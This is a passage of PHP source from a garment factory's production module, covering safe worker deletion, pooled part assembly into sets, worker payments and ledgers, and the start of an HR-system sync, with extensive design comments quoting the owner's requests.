        foreach ($ready as $w) {
            /* zp_save_worker is reused rather than re-implemented: it is what
               gives a blank code the next free W-number, and it is the only
               place that rule should live. */
            $r = zp_save_worker(0, $w['code'], $w['name'], $w['dept'], 1);
            if (!$r['ok']) throw new RuntimeException($r['error']);
            if ($w['stages']) zp_save_worker_stages((int)$r['id'], $w['stages']);
            $saved++;
        }
        db()->commit();
    } catch (Throwable $e) {
        try { db()->rollBack(); } catch (Throwable $e2) {}
        return ['ok' => false, 'saved' => 0, 'warn' => [],
                'errors' => ['Nothing was added — the database refused the sheet. ' . $e->getMessage()]];
    }
    return ['ok' => true, 'errors' => [], 'saved' => $saved, 'warn' => array_values(array_unique($warn))];
}

/* A WORKER WITH WAGES IS NEVER DELETED. Their name is on every entry they were
   paid for; removing the row would leave those wages belonging to nobody. */
/* WHAT STOPS A WORKER BEING DELETED IS MONEY, NOT HISTORY.
   ========================================================

   The rule was "any entry at all keeps them", and he found the hole in it:

     "i entered production but later deleted production so if not active
      production and any payment so then please allow delete"

   He is right. This counted EVERY row in zp_entries, cancelled ones
   included. So a worker entered by mistake, given one test entry, and then
   corrected by cancelling that entry, could never be removed — the app
   pointed at a cancelled entry as its reason, which is to say at nothing.
   Wages are the `amount` on an ACTIVE entry; a cancelled entry carries no
   money, by definition, because cancelling it is how money is taken back.

   So the test is ACTIVE entries only.

     any active entry     kept, set inactive. Their name is on wages that
                          were really paid and must stay readable forever.
     only cancelled ones  deleted, and the cancelled rows go with them —
                          left behind they would point at a worker who no
                          longer exists, and a name that cannot be looked
                          up is worse than a row that is gone. The message
                          says how many went, so nothing disappears quietly.
     nothing at all       deleted, as before. */
function zp_delete_worker(int $id): array {
    zp_ensure_schema();

    $a = db()->prepare("SELECT COUNT(*) FROM zp_entries WHERE worker_id=? AND status='active'");
    $a->execute([$id]);
    $active = (int)$a->fetchColumn();

    if ($active > 0) {
        db()->prepare("UPDATE zp_workers SET is_active=0 WHERE id=?")->execute([$id]);
        return ['ok' => true, 'deleted' => false,
                'msg' => 'That worker has ' . number_format($active) . ' live production entr'
                       . ($active === 1 ? 'y' : 'ies') . ' against their name, so they have been set '
                       . 'inactive instead of deleted. Every wage they were paid keeps their name on it. '
                       . 'Cancel those entries first if they were entered by mistake, and then this '
                       . 'worker can be deleted.'];
    }

    $c = db()->prepare("SELECT COUNT(*) FROM zp_entries WHERE worker_id=? AND status<>'active'");
    $c->execute([$id]);
    $cancelled = (int)$c->fetchColumn();

    db()->beginTransaction();
    try {
        if ($cancelled > 0) db()->prepare("DELETE FROM zp_entries WHERE worker_id=? AND status<>'active'")->execute([$id]);
        db()->prepare("DELETE FROM zp_workers WHERE id=?")->execute([$id]);
        /* The allotment goes with them. Left behind it would silently re-attach
           itself to whoever next took that auto-increment id. */
        db()->prepare("DELETE FROM zp_worker_stage WHERE worker_id=?")->execute([$id]);
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'deleted' => false,
                'msg' => 'Nothing was deleted. ' . $e->getMessage()];
    }

    return ['ok' => true, 'deleted' => true,
            'msg' => $cancelled > 0
                ? 'Worker deleted. They had no live production — the ' . number_format($cancelled)
                  . ' cancelled entr' . ($cancelled === 1 ? 'y was' : 'ies were')
                  . ' removed with them, since a cancelled entry carries no wage.'
                : 'Worker deleted — they had no entries.'];
}

/* ============================================================
   ASSEMBLY — turning finished PARTS into finished SETS
   ============================================================

   "we have to combine pack the goods as well based on parts produced on
    floor as to convert stock of parts"
   "allow parts to be used with any other PO ... we should not waste that
    leftover but would use it for any po whatever"

   THE POOL IS THE WHOLE IDEA. A finished part is not owned by the order
   that made it. A King bed sheet is a King bed sheet, and if PI-2291
   finished with forty spare, PI-2304 should be able to pack them. So
   parts are pooled by PART and SIZE LABEL, across every order line — and
   the label, not the size id, because size ids belong to one product and
   the same part is shared between products.

   WHAT COUNTS AS FINISHED. A part is finished for an order line when it
   has cleared EVERY operation on that part. So the finished count is the
   MINIMUM across its operations — 300 cut and 180 stitched is 180
   finished, not 480 and not 300.

   WHAT IS LEFT. Finished, less what earlier assemblies already took.

   NOTHING HERE TOUCHES THE WAGE LEDGER. Assembling does not unbook
   anybody's work; it records that pieces were consumed. The two are
   separate on purpose — a packer's wage is not undone by the packing. */

/* Every finished part piece, pooled.
   Returns [part_id][size_label] => ['made'=>, 'used'=>, 'left'=>,
            'by' => [ ['item_id','pi','made','left'] ... oldest first ]] */
function zp_part_pool(): array {
    zp_ensure_schema();
    $prog = zp_progress_map();
    $pool = [];

    foreach (zp_open_lines() as $l) {
        $itemId = (int)$l['item_id'];
        $pid    = (int)$l['product_id'];
        /* ANY SIZE OF THE PART (owner, 22 Nov 2026). Parts are booked without
           a real size — the size split is only the ordered % estimate — so a
           finished part is one pool per PART, whatever size it was booked on.
           The real size is decided at Make Sets. */
        $label = '*';

        foreach (zp_product_parts($pid) as $p) {
            $partId = (int)$p['id'];
            $ops = zp_part_ops($partId, true);
            if (!$ops) continue;                     // a part with no operations is never "finished"
            /* THE MINIMUM ACROSS ITS OPERATIONS. An operation nobody has
               booked yet is a zero, which is right: the part is not done. */
            $done = null;
            foreach ($ops as $o) {
                $q = (float)($prog['op'][$itemId][$partId][(int)$o['id']] ?? 0);
                $done = ($done === null) ? $q : min($done, $q);
            }
            $done = (float)($done ?? 0);
            if ($done <= 0.0001) continue;
            if (!isset($pool[$partId][$label]))
                $pool[$partId][$label] = ['made' => 0.0, 'used' => 0.0, 'left' => 0.0, 'by' => []];
            $pool[$partId][$label]['made'] += $done;
            $pool[$partId][$label]['by'][] = [
                'item_id' => $itemId, 'pi' => short_ref((string)$l['pi_no']),
                'pi_full' => (string)$l['pi_no'], 'made' => $done, 'used' => 0.0, 'left' => $done,
            ];
        }
    }

    /* WHAT EARLIER ASSEMBLIES ALREADY TOOK, charged back to the very order
       line it was taken from — so "still left on PI-2291" stays true. */
    try {
        foreach (db()->query("SELECT ap.part_id, ap.from_item_id, COALESCE(SUM(ap.qty),0) q
                              FROM zp_assembly_parts ap
                              JOIN zp_assembly a ON a.id = ap.assembly_id
                              WHERE a.status='active'
                              GROUP BY ap.part_id, ap.from_item_id")->fetchAll() as $r) {
            $pid = (int)$r['part_id']; $lbl = '*'; $q = (float)$r['q'];
            if (!isset($pool[$pid][$lbl])) continue;
            $pool[$pid][$lbl]['used'] += $q;
            foreach ($pool[$pid][$lbl]['by'] as &$b)
                if ($b['item_id'] === (int)$r['from_item_id']) { $b['used'] += $q; $b['left'] = round($b['made'] - $b['used'], 2); }
            unset($b);
        }
    } catch (Throwable $e) {}

    foreach ($pool as $pid => &$bySize) {
        foreach ($bySize as $lbl => &$e) {
            $e['made'] = round($e['made'], 2);
            $e['used'] = round($e['used'], 2);
            $e['left'] = round($e['made'] - $e['used'], 2);
            /* OLDEST ORDER FIRST. Leftovers are used before new pieces,
               which is the only order that stops old stock ageing forever. */
            usort($e['by'], fn($a, $b) => $a['item_id'] <=> $b['item_id']);
            $e['by'] = array_values(array_filter($e['by'], fn($b) => $b['left'] > 0.0001));
        }
        unset($e);
    }
    unset($bySize);
    return $pool;
}

/* Which sizes a product can be assembled in, and how many sets the pool
   can already make at each. */
function zp_assembly_sizes(int $productId): array {
    zp_ensure_schema();
    $out = [];
    foreach (zp_sizes($productId) as $sz) {
        $lbl = trim((string)$sz['size_label']);
        if ($lbl === '') continue;
        $p = zp_assembly_plan($productId, $lbl, 0);
        $out[] = ['label' => $lbl, 'can' => $p['can'], 'by' => $p['limit_by']];
    }
    return $out;
}

/* WHAT WOULD HAPPEN, worked out and shown before anything is written.
   $sets = 0 asks only "what could I make?". */
function zp_assembly_plan(int $productId, string $sizeLabel, float $sets, ?array $want = null): array {
    zp_ensure_schema();
    $sizeLabel = trim($sizeLabel);
    $out = ['ok' => false, 'error' => '', 'parts' => [], 'can' => 0.0, 'limit_by' => '',
            'short' => 0, 'offrecipe' => []];
    if ($productId <= 0 || $sizeLabel === '') { $out['error'] = 'Choose a product and a size.'; return $out; }

    $sizeId = 0;
    foreach (zp_sizes($productId) as $sz)
        if (mb_strtolower(trim((string)$sz['size_label'])) === mb_strtolower($sizeLabel)) { $sizeId = (int)$sz['id']; break; }
    if ($sizeId <= 0) { $out['error'] = 'That size is not on this product.'; return $out; }

    $parts  = zp_product_parts($productId);
    $qty    = zp_qty_map($productId);
    $pool   = zp_part_pool();
    $can    = null; $by = '';

    /* THE RECIPE IS THE DEFAULT, NOT THE LAW.
       ========================================

       Asked for after the first version shipped: "in case if I wana easy to
       make sets any product from leftover ... we will open to use with any
       finish products as selected to pack as set", and in the same breath
       "po wise completion automated is not so important".

       So the product's own parts still fill the table in and still do all
       the typing — that is the normal case and it should cost nothing. But
       $want, when given, is the operator's OWN list: a part dropped, a
       quantity changed, or a part this product never had, pulled out of the
       pool because that is what is on the floor tonight.

       Anything off-recipe is COUNTED AND NAMED, never refused. A set that
       does not match the recipe is his decision to make; a set built out of
       parts that do not exist is not, and that is the only thing refused. */
    $rows = [];
    $inRecipe = [];
    foreach ($parts as $p) {
        $partId = (int)$p['id'];
        $inRecipe[$partId] = true;
        $per = zp_qty_for($qty, $partId, $sizeId);
        $rows[$partId] = ['name' => (string)$p['part_name'], 'per' => $per,
                          'need' => round($per * $sets, 2), 'recipe' => true];
    }
    if ($want !== null) {
        /* Start again from what he actually typed. A recipe part he cleared
           is a part he means to leave out. */
        $names = [];
        foreach (zp_parts(false) as $p) $names[(int)$p['id']] = (string)$p['part_name'];
        $rows = [];
        foreach ($want as $partId => $q) {
            $partId = (int)$partId; $q = round((float)$q, 2);
            if ($partId <= 0 || $q <= 0) continue;
            $per = isset($inRecipe[$partId]) ? zp_qty_for($qty, $partId, $sizeId) : 0.0;
            $rows[$partId] = ['name' => $names[$partId] ?? ('Part #' . $partId),
                              'per' => $per, 'need' => $q, 'recipe' => isset($inRecipe[$partId])];
            if (!isset($inRecipe[$partId])) $out['offrecipe'][] = ($names[$partId] ?? ('Part #' . $partId)) . ' is not in this product';
        }
        foreach ($inRecipe as $partId => $_)
            if (!isset($rows[$partId]) && zp_qty_for($qty, $partId, $sizeId) > 0)
                $out['offrecipe'][] = (string)($names[$partId] ?? 'A part') . ' is in this product but left out';
    }
    if (!$rows && $want === null) { $out['error'] = 'This product has no parts yet — add them in Product Master.'; return $out; }

    foreach ($rows as $partId => $row) {
        $per    = $row['per'];
        $e      = $pool[$partId]['*'] ?? ['made' => 0.0, 'used' => 0.0, 'left' => 0.0, 'by' => []];   // any size of the part
        $need   = round($row['need'], 2);
        /* A PART THAT GOES IN TWICE HALVES WHAT ITS PILE IS WORTH. 840
           pillow cases at 2 per set is 420 sets, not 840. */
        /* The ceiling is only meaningful for parts the RECIPE names — a
           part added by hand has no "per set" and cannot say how many sets
           the product makes. */
        if ($row['recipe'] && $per > 0) {
            $c = floor($e['left'] / $per);
            if ($can === null || $c < $can) { $can = $c; $by = $row['name']; }
        }
        if ($need > $e['left'] + 0.0001) $out['short']++;
        $out['parts'][] = [
            'part_id' => $partId, 'name' => $row['name'], 'recipe' => $row['recipe'],
            'per' => $per, 'need' => $need,
            'left' => $e['left'], 'made' => $e['made'], 'used' => $e['used'],
            'by' => $e['by'],
            'shortfall' => max(0.0, round($need - $e['left'], 2)),
        ];
    }
    $out['can'] = ($can === null || $can === INF) ? 0.0 : (float)$can;
    $out['limit_by'] = $by;
    $out['ok'] = true;
    return $out;
}

/* EVERY FINISHED PART YOU COULD REACH FOR, this product's own first.

   "during make sets we can see list of parts as close to selecting also on
    priority but we will open to use with any finish products as selected
    to pack as set"

   So: the parts this product is made of come first and are marked, because
   nine times out of ten that is what is wanted and it should be under the
   cursor. Everything else with stock at this size follows — a part from
   another product, a leftover nobody planned for — because the tenth time
   is the whole reason he asked.

   Only parts with something LEFT are offered. A list that shows things you
   cannot take is a list you learn to distrust. */
function zp_pool_offer(int $productId, string $sizeLabel, array $already = []): array {
    zp_ensure_schema();
    $sizeLabel = trim($sizeLabel);
    if ($sizeLabel === '') return [];
    $pool = zp_part_pool();
    $mine = [];
    foreach (zp_product_parts($productId) as $p) $mine[(int)$p['id']] = true;

    $out = [];
    foreach (zp_parts(false) as $p) {
        $id = (int)$p['id'];
        if (isset($already[$id])) continue;                 // already on the sheet
        $e = $pool[$id]['*'] ?? null;                       // any size of the part
        if (!$e || $e['left'] <= 0.0001) continue;          // nothing to take
        $out[] = ['id' => $id, 'name' => (string)$p['part_name'],
                  'left' => $e['left'], 'mine' => isset($mine[$id]),
                  'by' => $e['by']];
    }
    usort($out, function ($a, $b) {
        if ($a['mine'] !== $b['mine']) return $b['mine'] <=> $a['mine'];   // this product first
        return strnatcasecmp($a['name'], $b['name']);
    });
    return $out;
}

/* Write it. Parts are taken OLDEST ORDER FIRST and each piece records the
   order line it came from.

   REFUSED IF THE POOL CANNOT COVER IT. This is the one place in the whole
   module that refuses rather than warns, and the reason is narrow:
   everything else he has asked me to allow is a FACT being written down —
   goods really did leave the gate, a worker really was paid an advance.
   Assembling sets that no parts exist for is not a fact. It would invent
   finished stock, and every figure downstream would be wrong with nothing
   on any screen to say why. */
function zp_assembly_save(string $date, int $productId, string $sizeLabel, float $sets,
                          ?int $proformaItemId, string $note, ?int $userId = null,
                          ?array $want = null): array {
    zp_ensure_schema();
    $date = trim($date) !== '' ? $date : date('Y-m-d');
    if ($date > date('Y-m-d')) return ['ok' => false, 'error' => 'An assembly cannot be dated in the future.'];
    if ($sets <= 0)            return ['ok' => false, 'error' => 'How many sets? Nothing was saved.'];

    $plan = zp_assembly_plan($productId, $sizeLabel, $sets, $want);
    if (!$plan['ok']) return ['ok' => false, 'error' => $plan['error']];
    if (!$plan['parts']) return ['ok' => false, 'error' => 'No parts on the sheet — nothing to make a set out of.'];

    /* THE ONLY REFUSAL: a part that is not there.
       Measured per part rather than against the set ceiling, because with
       a hand-written list there may be no ceiling to measure — a part he
       added by hand has no "per set" to divide by. Short is short either
       way, and this says exactly which. */
    $short = [];
    foreach ($plan['parts'] as $p) if ($p['shortfall'] > 0)
        $short[] = $p['name'] . ' (' . rtrim(rtrim(number_format($p['shortfall'], 2), '0'), '.') . ' short)';
    if ($short) {
        return ['ok' => false, 'error' => 'Not enough parts at ' . $sizeLabel . '. Short on: '
              . implode(', ', $short)
              . '. Assembling anyway would create finished stock that was never produced.'];
    }

    db()->beginTransaction();
    try {
        db()->prepare("INSERT INTO zp_assembly (made_date, product_id, size_label, sets_made, proforma_item_id, note, created_by)
                       VALUES (?,?,?,?,?,?,?)")
            ->execute([$date, $productId, $sizeLabel, $sets, $proformaItemId ?: null, trim($note) ?: null, $userId]);
        $aid = (int)db()->lastInsertId();

        $ins = db()->prepare("INSERT INTO zp_assembly_parts (assembly_id, part_id, size_label, from_item_id, qty) VALUES (?,?,?,?,?)");
        /* the order the sets are credited to gives its OWN parts first, then
           the oldest leftovers of any order */
        $ownPi = '';
        if ($proformaItemId) { $q0 = db()->prepare('SELECT pf.pi_no FROM proforma_items pi JOIN proforma_invoices pf ON pf.id = pi.proforma_id WHERE pi.id=?'); $q0->execute([$proformaItemId]); $ownPi = (string)$q0->fetchColumn(); }
        foreach ($plan['parts'] as $p) {
            $want = round($p['need'], 2);
            if ($want <= 0) continue;
            if ($ownPi !== '') usort($p['by'], fn($a, $b) => [($a['pi_full'] ?? '') !== $ownPi, $a['item_id']] <=> [($b['pi_full'] ?? '') !== $ownPi, $b['item_id']]);
            /* OLDEST ORDER FIRST, and it is written down which order each
               piece came from. Without that, "what is still left on
               PI-2291" could never be answered again. */
            foreach ($p['by'] as $b) {
                if ($want <= 0.0001) break;
                $take = min($want, $b['left']);
                if ($take <= 0.0001) continue;
                $ins->execute([$aid, $p['part_id'], $sizeLabel, $b['item_id'], round($take, 2)]);
                $want = round($want - $take, 2);
            }
            if ($want > 0.0001) throw new RuntimeException('Ran out of ' . $p['name'] . ' while writing — nothing saved.');
        }
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'error' => 'Nothing was saved. ' . $e->getMessage()];
    }
    /* OFF-RECIPE IS NEWS, NOT AN ERROR. It is handed back so the screen can
       say it once, after the set is safely made. */
    return ['ok' => true, 'error' => '', 'id' => $aid, 'offrecipe' => $plan['offrecipe']];
}

/* An assembly taken back. Cancelled, never deleted — the parts return to
   the pool because zp_part_pool() only counts active ones. */
function zp_assembly_cancel(int $id, string $reason, ?int $userId = null): array {
    zp_ensure_schema();
    $reason = trim($reason);
    if ($reason === '') return ['ok' => false, 'error' => 'Give a reason — a correction with no reason cannot be checked later.'];
    try {
        $s = db()->prepare("SELECT status FROM zp_assembly WHERE id=?"); $s->execute([$id]);
        $st = $s->fetchColumn();
        if ($st === false)    return ['ok' => false, 'error' => 'That assembly no longer exists.'];
        if ($st !== 'active') return ['ok' => false, 'error' => 'That assembly was already cancelled.'];
        db()->prepare("UPDATE zp_assembly SET status='cancelled', cancelled_by=?, cancelled_at=NOW(), cancel_reason=? WHERE id=?")
            ->execute([$userId, $reason, $id]);
    } catch (Throwable $e) { return ['ok' => false, 'error' => 'Could not cancel it. ' . $e->getMessage()]; }
    return ['ok' => true, 'error' => ''];
}

/* ASSEMBLED STOCK — packed sets that exist and have not been consumed yet.

   "where i asked only allow consumption against assembled items instead
    opened also allow multiple assembled lines as show list of ready packed
    assembled product so can use stock and keep ledger"

   Consumption used to offer every product in the master, whether or not a
   single set of it had ever been packed. That is how a consumption gets
   booked against a product nobody made: the materials leave the store, the
   sets never existed, and the two sides of the sheet describe different
   days.

   So the list is what has actually been ASSEMBLED, by product and size,
   less what earlier consumption sheets already accounted for.

   Returns [ ['product_id','product','size','made','used','left'] ... ],
   biggest balance first, and only rows with something left. */
function zp_assembled_stock(): array {
    zp_ensure_schema();
    $made = [];
    try {
        foreach (db()->query("SELECT a.product_id, a.size_label, COALESCE(SUM(a.sets_made),0) q,
                                     p.name product_name
                              FROM zp_assembly a LEFT JOIN products p ON p.id = a.product_id
                              WHERE a.status='active'
                              GROUP BY a.product_id, a.size_label, p.name")->fetchAll() as $r) {
            $k = (int)$r['product_id'] . '|' . (string)$r['size_label'];
            $made[$k] = ['product_id' => (int)$r['product_id'],
                         'product' => (string)($r['product_name'] ?? ''),
                         'size' => (string)$r['size_label'],
                         'made' => round((float)$r['q'], 2), 'used' => 0.0];
        }
    } catch (Throwable $e) { return []; }
    if (!$made) return [];

    /* WHAT CONSUMPTION HAS ALREADY ACCOUNTED FOR. A cancelled sheet does
       not count, the same rule every other balance in the app follows. */
    try {
        foreach (db()->query("SELECT i.product_id, i.size_label, COALESCE(SUM(i.qty),0) q
                              FROM inv_consumption_items i
                              JOIN inv_consumption c ON c.id = i.con_id
                              WHERE i.side='output' AND i.product_id IS NOT NULL
                                AND COALESCE(c.status,'draft') <> 'cancelled'
                              GROUP BY i.product_id, i.size_label")->fetchAll() as $r) {
            $k = (int)$r['product_id'] . '|' . (string)$r['size_label'];
            if (isset($made[$k])) $made[$k]['used'] += round((float)$r['q'], 2);
        }
    } catch (Throwable $e) {}

    $out = [];
    foreach ($made as $m) {
        $m['left'] = round($m['made'] - $m['used'], 2);
        if ($m['left'] <= 0.0001) continue;
        $out[] = $m;
    }
    usort($out, fn($a, $b) => $b['left'] <=> $a['left']);
    return $out;
}

/* What has been assembled, newest first. */
function zp_assembly_list(int $limit = 100): array {
    zp_ensure_schema();
    $out = [];
    try {
        foreach (db()->query("SELECT a.*, p.name product_name
                              FROM zp_assembly a LEFT JOIN products p ON p.id = a.product_id
                              ORDER BY a.id DESC LIMIT " . (int)$limit)->fetchAll() as $r) {
            $r['parts'] = [];
            $out[(int)$r['id']] = $r;
        }
        if ($out) {
            $in = implode(',', array_map('intval', array_keys($out)));
            foreach (db()->query("SELECT ap.*, pt.part_name FROM zp_assembly_parts ap
                                  LEFT JOIN zp_parts pt ON pt.id = ap.part_id
                                  WHERE ap.assembly_id IN ($in)")->fetchAll() as $r)
                $out[(int)$r['assembly_id']]['parts'][] = $r;
        }
    } catch (Throwable $e) {}
    return array_values($out);
}

/* ============================================================
   PAYING A WORKER — earned, paid, balance. Nothing else.
   ============================================================

   "just deal financie for workers only against production so simple pay
    cash system very simple worker ledger etc"

   So this is not an accounting system and deliberately never becomes one.
   There is no chart of accounts, no cash account, no voucher, no double
   entry. There are two numbers about one person:

     EARNED   the sum of what production booked to them (zp_entries.amount,
              active rows only — a cancelled entry was never earned)
     PAID     the sum of what was handed to them (zp_pay, active rows only)

   and the only thing anybody wants to know, which is the difference.

   A PAYMENT IS NEVER DELETED, it is cancelled — the same rule the wage
   entries follow, and for the same reason: a correction has to stay
   readable or an argument about money cannot be settled. */

/* [worker_id => earned] — one query for the whole floor. */
function zp_earned_map(): array {
    zp_ensure_schema();
    $out = [];
    try {
        foreach (db()->query("SELECT worker_id, COALESCE(SUM(amount),0) a
                              FROM zp_entries WHERE status='active' GROUP BY worker_id")->fetchAll() as $r)
            $out[(int)$r['worker_id']] = round((float)$r['a'], 2);
    } catch (Throwable $e) {}
    return $out;
}

/* [worker_id => paid] */
function zp_paid_map(): array {
    zp_ensure_schema();
    $out = [];
    try {
        foreach (db()->query("SELECT worker_id, COALESCE(SUM(amount),0) a
                              FROM zp_pay WHERE status='active' GROUP BY worker_id")->fetchAll() as $r)
            $out[(int)$r['worker_id']] = round((float)$r['a'], 2);
    } catch (Throwable $e) {}
    return $out;
}

/* Every worker with what they have earned, been paid and are owed.
   ACTIVE WORKERS, PLUS ANYONE STILL OWED MONEY. Somebody switched off with
   a balance outstanding must not vanish from the screen that pays them —
   that is how a wage gets forgotten. */
function zp_worker_balances(): array {
    zp_ensure_schema();
    $earned = zp_earned_map(); $paid = zp_paid_map();
    $out = [];
    foreach (zp_workers(false) as $w) {
        $id = (int)$w['id'];
        $e = $earned[$id] ?? 0.0; $p = $paid[$id] ?? 0.0;
        $bal = round($e - $p, 2);
        if (!(int)$w['is_active'] && abs($bal) < 0.005 && $e == 0.0) continue;
        $out[] = [
            'id' => $id, 'code' => (string)$w['worker_code'], 'name' => (string)$w['worker_name'],
            'dept' => (string)($w['department'] ?? ''), 'active' => (int)$w['is_active'],
            'earned' => $e, 'paid' => $p, 'balance' => $bal,
        ];
    }
    usort($out, fn($a, $b) => $b['balance'] <=> $a['balance']);
    return $out;
}

/* $rows = [ ['worker_id' => int, 'amount' => float, 'note' => string], ... ]

   ALL OF THEM OR NONE, like every other import in this module. Paying half
   a floor and being told nothing is how a worker is paid twice. */
function zp_pay_save(string $date, array $rows, ?int $userId = null): array {
    zp_ensure_schema();
    $date = trim($date) !== '' ? $date : date('Y-m-d');
    if ($date > date('Y-m-d')) return ['ok' => false, 'saved' => 0, 'total' => 0.0, 'errors' => ['A payment cannot be dated in the future.']];

    $known = []; foreach (zp_workers(false) as $w) $known[(int)$w['id']] = (string)$w['worker_name'];
    $bal = []; foreach (zp_worker_balances() as $b) $bal[$b['id']] = $b['balance'];

    $clean = []; $errors = []; $seen = [];
    foreach ($rows as $i => $r) {
        $wid = (int)($r['worker_id'] ?? 0);
        $amt = round((float)str_replace(',', '', (string)($r['amount'] ?? 0)), 2);
        if ($wid <= 0 && $amt == 0.0) continue;                   // a blank line is a spare row
        $line = 'Line ' . ((int)$i + 1);
        if ($wid <= 0)            { $errors[] = "$line: no worker chosen."; continue; }
        if (!isset($known[$wid])) { $errors[] = "$line: that worker is not on the list."; continue; }
        if ($amt <= 0)            { $errors[] = "$line: " . $known[$wid] . " has no amount."; continue; }
        /* THE SAME PERSON TWICE IN ONE SHEET is almost always a slip, and
           the second line would quietly double their pay. */
        if (isset($seen[$wid]))   { $errors[] = "$line: " . $known[$wid] . " is on this sheet twice."; continue; }
        $seen[$wid] = true;
        $clean[] = ['worker_id' => $wid, 'amount' => $amt, 'note' => trim((string)($r['note'] ?? ''))];
    }
    if ($errors) return ['ok' => false, 'saved' => 0, 'total' => 0.0, 'errors' => $errors, 'warn' => []];
    if (!$clean) return ['ok' => false, 'saved' => 0, 'total' => 0.0, 'errors' => ['Nothing to pay — every line is empty.'], 'warn' => []];

    /* PAYING MORE THAN IS OWED IS A WARNING, NOT A REFUSAL. An advance
       before the week is booked is ordinary, and refusing it would send
       people back to paying cash off the books. It is said, and the
       balance simply goes negative, which is the truth. */
    $warn = [];
    foreach ($clean as $c) {
        $owed = $bal[$c['worker_id']] ?? 0.0;
        if ($c['amount'] > $owed + 0.005)
            $warn[] = $known[$c['worker_id']] . ' — paid ' . number_format($c['amount'], 2)
                    . ' against ' . number_format(max(0, $owed), 2) . ' owed';
    }

    db()->beginTransaction();
    try {
        $ins = db()->prepare("INSERT INTO zp_pay (pay_date, worker_id, amount, note, created_by) VALUES (?,?,?,?,?)");
        foreach ($clean as $c) $ins->execute([$date, $c['worker_id'], $c['amount'], $c['note'] ?: null, $userId]);
        db()->commit();
    } catch (Throwable $e) {
        db()->rollBack();
        return ['ok' => false, 'saved' => 0, 'total' => 0.0, 'errors' => ['Nothing was saved. ' . $e->getMessage()], 'warn' => []];
    }
    return ['ok' => true, 'saved' => count($clean),
            'total' => round(array_sum(array_column($clean, 'amount')), 2),
            'errors' => [], 'warn' => $warn];
}

/* A payment taken back. Never deleted — see the note at the top. */
function zp_pay_cancel(int $id, string $reason, ?int $userId = null): array {
    zp_ensure_schema();
    $reason = trim($reason);
    if ($reason === '') return ['ok' => false, 'error' => 'Give a reason — a correction with no reason cannot be checked later.'];
    try {
        $s = db()->prepare("SELECT status FROM zp_pay WHERE id=?"); $s->execute([$id]);
        $st = $s->fetchColumn();
        if ($st === false)     return ['ok' => false, 'error' => 'That payment no longer exists.'];
        if ($st !== 'active')  return ['ok' => false, 'error' => 'That payment was already cancelled.'];
        db()->prepare("UPDATE zp_pay SET status='cancelled', cancelled_by=?, cancelled_at=NOW(), cancel_reason=? WHERE id=?")
            ->execute([$userId, $reason, $id]);
    } catch (Throwable $e) { return ['ok' => false, 'error' => 'Could not cancel it. ' . $e->getMessage()]; }
    return ['ok' => true, 'error' => ''];
}

/* ONE WORKER'S LEDGER — what they earned and what they were paid, in date
   order, with the balance after every line. This is the whole "worker
   ledger" he asked for and there is nothing else in it.

   Work is summed PER DAY rather than listed per operation: a stitcher has
   forty entries in a week and the question being answered here is "what do
   I owe you", not "what did you do at 11am". The daily total is the line
   somebody can argue with. */
function zp_worker_ledger(int $workerId, int $limit = 400): array {
    zp_ensure_schema();
    if ($workerId <= 0) return [];
    $rows = [];
    try {
        foreach (db()->query("SELECT entry_date d, COALESCE(SUM(amount),0) a, COUNT(*) n
                              FROM zp_entries WHERE status='active' AND worker_id=" . (int)$workerId . "
                              GROUP BY entry_date")->fetchAll() as $r)
            $rows[] = ['date' => (string)$r['d'], 'kind' => 'earned', 'id' => 0,
                       'what' => (int)$r['n'] . ' job' . ((int)$r['n'] === 1 ? '' : 's') . ' booked',
                       'in' => round((float)$r['a'], 2), 'out' => 0.0, 'note' => ''];
    } catch (Throwable $e) {}
    try {
        foreach (db()->query("SELECT id, pay_date d, amount a, note, status
                              FROM zp_pay WHERE worker_id=" . (int)$workerId)->fetchAll() as $r) {
            /* A CANCELLED PAYMENT IS SHOWN, STRUCK THROUGH, AND COUNTS FOR
               NOTHING. Hiding it would make the balance look like it moved
               on its own. */
            $live = (string)$r['status'] === 'active';
            $rows[] = ['date' => (string)$r['d'], 'kind' => $live ? 'paid' : 'cancelled', 'id' => (int)$r['id'],
                       'what' => $live ? 'Cash paid' : 'Cash paid — cancelled',
                       'in' => 0.0, 'out' => $live ? round((float)$r['a'], 2) : 0.0,
                       'shown' => round((float)$r['a'], 2),
                       'note' => (string)($r['note'] ?? '')];
        }
    } catch (Throwable $e) {}

    usort($rows, function ($a, $b) {
        if ($a['date'] !== $b['date']) return strcmp($a['date'], $b['date']);
        /* Earned before paid on the same day — you cannot be paid for work
           that is not booked yet, and the running balance reads wrong if
           the payment lands first. */
        return ($a['kind'] === 'earned' ? 0 : 1) <=> ($b['kind'] === 'earned' ? 0 : 1);
    });
    $run = 0.0;
    foreach ($rows as &$r) { $run = round($run + $r['in'] - $r['out'], 2); $r['balance'] = $run; }
    unset($r);
    return array_slice($rows, -$limit);
}

/* ============================================================
   THE HR APP IS THE MASTER LIST OF PEOPLE
   ============================================================

   Asked for in his words:
     "use my this token key to get exact production_workers.php as update
      button on this page ... let department also save into system as it as
      well stage i will manual edit easily one by one ... if any id or
      worker removed so you do not remove here even if its started job
      somewhere but give me alert ... if add some worker with new ids name
      and department so add easily same way and tell me only that adding
      new simple alert msg"

   THE RULES, AND THEY ARE HIS, NOT MINE:

     EMPNO IS THE PERSON.  Matched against worker_code. Not the name — two
     people share a name, and a name is the thing most likely to be
     re-typed. The employee number is what HR guarantees.

     NEW PEOPLE ARE ADDED.  Code, name and department, exactly as HR spells
     them. Reported by name so he can see who arrived.

     NAMES AND DEPARTMENTS ARE FOLLOWED.  HR owns those two facts; when
     they change there, they change here, and every change is listed.

     STAGES ARE NEVER TOUCHED.  "stage i will manual edit easily one by
     one." A sync that reset stage allotments would undo an afternoon's
     work every time it ran, and would do it silently.

     NOBODY IS EVER REMOVED.  Not deactivated either. A worker who has left
     HR may still have unpaid wages, a half-finished bundle on the floor, or
     an entry booked this morning. They are REPORTED — never touched. That
     is the difference between a sync and a wrecking ball, and he asked for
     it explicitly.

   THE TOKEN IS NOT IN THIS FILE. It lives in zp_meta, set once from the
   screen, and it is never printed back in full — the same rule as the
   Redis password. It is also sent over plain http to that portal, which is
   his network's decision, not something this code can fix; the screen says
   so once rather than pretending otherwise. */

function zp_hr_url(): string   { return trim(zp_meta_get('hr_url')); }
function zp_hr_token(): string { return trim(zp_meta_get('hr_token')); }
function zp_hr_configured(): bool { return zp_hr_url() !== '' && zp_hr_token() !== ''; }

